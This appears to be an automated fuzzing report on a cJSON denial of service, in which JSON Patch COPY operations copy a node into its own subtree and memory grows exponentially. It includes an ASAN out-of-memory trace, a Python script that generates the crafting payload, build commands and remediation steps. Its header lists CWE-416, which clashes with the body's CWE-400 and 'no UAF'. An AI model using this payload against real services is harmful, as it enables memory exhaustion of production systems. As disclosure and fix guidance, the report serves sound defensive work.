# cJSON

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-416
**Upstream report**: [#1060](https://github.com/DaveGamble/cJSON/issues/1060)
**Evidence type**: ASAN

---


## Finding 1: cJSONUtils_ApplyPatches COPY/MOVE allows copying a node into its own subtree, causing exponential tree growth and out-of-memory DoS

- **Severity**: medium
- **CWE**: CWE-400
- **Sanitizer**: libFuzzer out-of-memory (ASAN+UBSAN-instrumented binary)
- **Location**: `cJSON_Utils.c:915-947 (apply_patch COPY/MOVE branch: 932 get_item_from_pointer / 938 cJSON_Duplicate) -> cJSON.c:2802/2839 (cJSON_Duplicate_rec) -> cJSON.c:243 (cJSON_New_Item malloc)`

**Root cause.** The COPY branch of cJSONUtils_ApplyPatches (cJSON_Utils.c ~915-947) resolves the "from" node via get_item_from_pointer, deep-copies it with cJSON_Duplicate(value, 1) and writes it to "path", but never enforces the RFC 6902 §4.3 rule that "from" must not be a true prefix of "path" (a node may not be copied into its own subtree). With an attacker-supplied array of from="/a", path="/a/cN" copies, every COPY duplicates an ever-larger /a subtree (containing all previous copies) back inside /a, so the object tree grows exponentially and develops deep self-referential chains; any later cJSON_Duplicate_rec (cJSON.c:2802/2839) deep copy or cJSON_Delete walks that chain recursively, allocating one heap node per level via cJSON_New_Item (cJSON.c:243) until CJSON_CIRCULAR_LIMIT=10000 (cJSON.h) aborts — but only after gigabytes are allocated. A 5783-byte input deterministically forces ~1.8 GB of allocation; a 2541-byte input forces ~2.3-3 GB. This is an uncontrolled-resource-consumption DoS (CWE-400 / CWE-674): no OOB read/write, no UAF, no UB.

**Impact.** An attacker only needs to submit a 2.5-5.8 KB JSON document to any service that calls cJSONUtils_ApplyPatches (an RFC 6902 JSON Patch endpoint, config hot-reload API, message/rule engine, etc.), and the process deterministically allocates ~1.8-3 GB of memory and burns seconds to ~15 s of CPU, aborting with an out-of-memory failure (EXIT=71) under ASan/libFuzzer rss limits. Concurrent submissions exhaust server memory quickly, causing global denial of service. The official cjson_read_fuzzer (parse+print+minify path only) exits cleanly in 0 ms on the same inputs, proving the flaw is in the library's public patch-apply API. No data disclosure, no code execution.

**Remediation.** 1) Add an RFC 6902 ancestry check in the COPY/MOVE branch of apply_patch: after resolving "from" and "path", reject the operation when "from" is a true prefix of "path" (or the node "from" resolves to lies inside "path"'s subtree). 2) Move the depth/circular-reference check in cJSON_Duplicate_rec (cJSON.c:2802) to before cJSON_New_Item; the current CJSON_CIRCULAR_LIMIT is a post-allocation check that still allocates first. 3) Optionally cap the total node count of a single patch application.

**Reproduction.**

- PoC file: `crashes/oom-09c0dbc4073f30704cccb25a2cc4accdfc31ebf1`
- Exit code: `71`

```
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: 3246815669
INFO: Loaded 1 modules   (3975 inline 8-bit counters): 3975 [0x55b57e89e8b8, 0x55b57e89f83f),
INFO: Loaded 1 PC tables (3975 PCs): 3975 [0x55b57e89f840,0x55b57e8af0b0),
./out/cjson_fuzzer: Running 1 inputs 1 time(s) each.
Running: crashes/oom-09c0dbc4073f30704cccb25a2cc4accdfc31ebf1
==1505672== ERROR: libFuzzer: out-of-memory (used: 1831Mb; limit: 1800Mb)
   To change the out-of-memory limit use -rss_limit_mb=<N>

Live Heap Allocations: 888800097 bytes in 25996866 chunks; quarantined: 6212577 bytes in 186974 chunks; 23464 other chunks; total chunks: 26207304; showing top 95% (at most 8 unique contexts)
787128064 byte(s) (88%) in 12298876 allocation(s)
    #0 0x55b57e7283d4 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55b57e780ccf in cJSON_New_Item /src/cjson/cJSON.c:243:27
    #2 0x55b57e780ccf in cJSON_Duplicate_rec /src/cjson/cJSON.c:2802:15
    #3 0x55b57e781552 in cJSON_Duplicate_rec /src/cjson/cJSON.c:2839:20
    #4 0x55b57e781552 in cJSON_Duplicate_rec /src/cjson/cJSON.c:2839:20
    ...(30+ consecutive cJSON_Duplicate_rec self-recursive frames, cJSON.c:2839:20)...
    #21 0x55b57e78ae30 in apply_patch /src/cjson/cJSON_Utils.c:932:21
    #22 0x55b57e78a0fc in cJSONUtils_ApplyPatches /src/cjson/cJSON_Utils.c:1056:18
    #23 0x55b57e76c437 in LLVMFuzzerTestOneInput /src/task/harness.c:119:31
    #24 0x55b57e7af1bd in fuzzer::Fuzzer::ExecuteCallback /src/llvm-project/compiler-rt/lib/fuzzer/FuzzerLoop.cpp:619:13
    ...
SUMMARY: libFuzzer: out-of-memory
```

**Reproducer command.**

```bash
# =============================================================
# standalone reproduction command (runs on any machine; requires clang 10+ and libFuzzer support)
# =============================================================
# note: cJSON is a single-file library, cJSON.c/cJSON.h/cJSON_Utils.c/cJSON_Utils.h are located in
# repository root; harness.c is the AEGIS driver (source see harness_source below).
#
# step 1: generate the POC input (rebuild poc1.bin from the poc content embedded in the report)
python3 - <<'EOF'
import sys
obj = b'{"a":'*400 + b'1,"k0":1}' + b',"k0":1}'*399
util = b'[' + b','.join(b'{"op":"copy","from":"/a","path":"/a/c%d"}' % i for i in range(1,15)) + b']'
sys.stdout.buffer.write(b'\x04' + obj + b'\x00' + util)
EOF
> poc1.bin
# (poc2.bin of trigger path 2 is rebuilt from the full hex dump of poc_hex:
#   xxd -r -p requires stripping the line-number/ASCII columns, or use base64:
#   echo '<b64>' | base64 -d > poc2.bin)
# (poc3.bin of trigger path 3: change the copy loop to range(1,14), the rest is the same)

# step 2: build (equivalent to the core steps of oss-fuzz-build.sh: ASAN+UBSAN+fuzzer)
clang -fsanitize=address,undefined -fsanitize-coverage=inline-8bit-counters,pc-table,trace-cmp -I. -c cJSON.c -o cJSON.o
clang -fsanitize=address,undefined -fsanitize-coverage=inline-8bit-counters,pc-table,trace-cmp -I. -c cJSON_Utils.c -o cJSON_Utils.o
ar rcs libcjson_fuzz.a cJSON.o cJSON_Utils.o
clang -fsanitize=address,undefined -fsanitize-coverage=inline-8bit-counters,pc-table,trace-cmp -I. -c harness.c -o harness.o
clang++ -fsanitize=address,undefined harness.o libcjson_fuzz.a -fsanitize=fuzzer -lm -o cjson_fuzzer

# step 3: reproduce the OOM (set rss_limit below the input peak, see each trigger's exit/peak)
./cjson_fuzzer -runs=1 -rss_limit_mb=1800 poc1.bin    # trigger path 1 -> used 1831Mb -> EXIT 71
./cjson_fuzzer -runs=1 -rss_limit_mb=2048 poc2.bin    # trigger path 2 -> used 2309Mb -> EXIT 71
./cjson_fuzzer -runs=1 -rss_limit_mb=700  poc3.bin    # trigger path 3 -> used  811Mb -> EXIT 71
# note: if the local machine has enough memory, use a high rss_limit to observe the peak rather than the crash:
#   /usr/bin/time -v ./cjson_fuzzer -runs=1 -rss_limit_mb=8192 poc2.bin
#   -> Maximum resident set size ~3061380 KB (~3GB),User time ~14.3s
```

---
